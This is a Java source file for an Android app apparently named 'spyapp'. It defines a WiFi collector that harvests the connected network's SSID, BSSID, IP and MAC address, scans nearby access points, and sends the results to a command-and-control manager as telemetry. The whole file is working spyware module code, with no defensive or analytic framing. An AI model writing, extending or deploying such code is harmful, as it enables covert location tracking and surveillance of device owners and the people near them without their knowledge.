package com.spyapp.collector;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import org.json.JSONArray;
import org.json.JSONObject;
import java.util.List;

/**
 * WiFi Environment Collector
 * Harvests nearby WiFi access points, connected SSID, BSSID, signal strength
 */
public class WifiCollector {
    
    private static final String TAG = "WifiCollector";
    private final Context context;
    private final C2Manager c2Manager;
    private final WifiManager wifiManager;
    
    public WifiCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
        this.wifiManager = (WifiManager) context.getApplicationContext().getSystemService(Context.WIFI_SERVICE);
    }
    
    /**
     * Collects WiFi network information and nearby access points
     */
    public void collect() {
        if (!checkPermissions()) {
            Log.w(TAG, "WiFi permissions not granted");
            return;
        }
        
        try {
            JSONObject json = new JSONObject();
            
            // Current connection info
            WifiInfo wifiInfo = wifiManager.getConnectionInfo();
            if (wifiInfo != null) {
                json.put("connected_ssid", wifiInfo.getSSID());
                json.put("connected_bssid", wifiInfo.getBSSID());
                json.put("connected_rssi", wifiInfo.getRssi());
                json.put("link_speed", wifiInfo.getLinkSpeed());
                json.put("frequency", wifiInfo.getFrequency());
                json.put("ip_address", intToIp(wifiInfo.getIpAddress()));
                json.put("mac_address", wifiInfo.getMacAddress());
            }
            
            // Scan nearby networks
            wifiManager.startScan();
            List<ScanResult> scanResults = wifiManager.getScanResults();
            
            JSONArray networksArray = new JSONArray();
            for (ScanResult result : scanResults) {
                JSONObject network = new JSONObject();
                network.put("ssid", result.SSID);
                network.put("bssid", result.BSSID);
                network.put("capabilities", result.capabilities);
                network.put("frequency", result.frequency);
                network.put("level", result.level); // Signal strength
                network.put("timestamp", result.timestamp);
                networksArray.put(network);
            }
            
            json.put("nearby_networks", networksArray);
            json.put("scan_count", scanResults.size());
            
            c2Manager.sendTelemetry("wifi", json);
            Log.d(TAG, "WiFi info transmitted: " + scanResults.size() + " networks found");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to collect WiFi info", e);
        }
    }
    
    private String intToIp(int ip) {
        return (ip & 0xFF) + "." +
               ((ip >> 8) & 0xFF) + "." +
               ((ip >> 16) & 0xFF) + "." +
               ((ip >> 24) & 0xFF);
    }
    
    private boolean checkPermissions() {
        return ActivityCompat.checkSelfPermission(context, Manifest.permission.ACCESS_FINE_LOCATION) 
               == PackageManager.PERMISSION_GRANTED;
    }
}
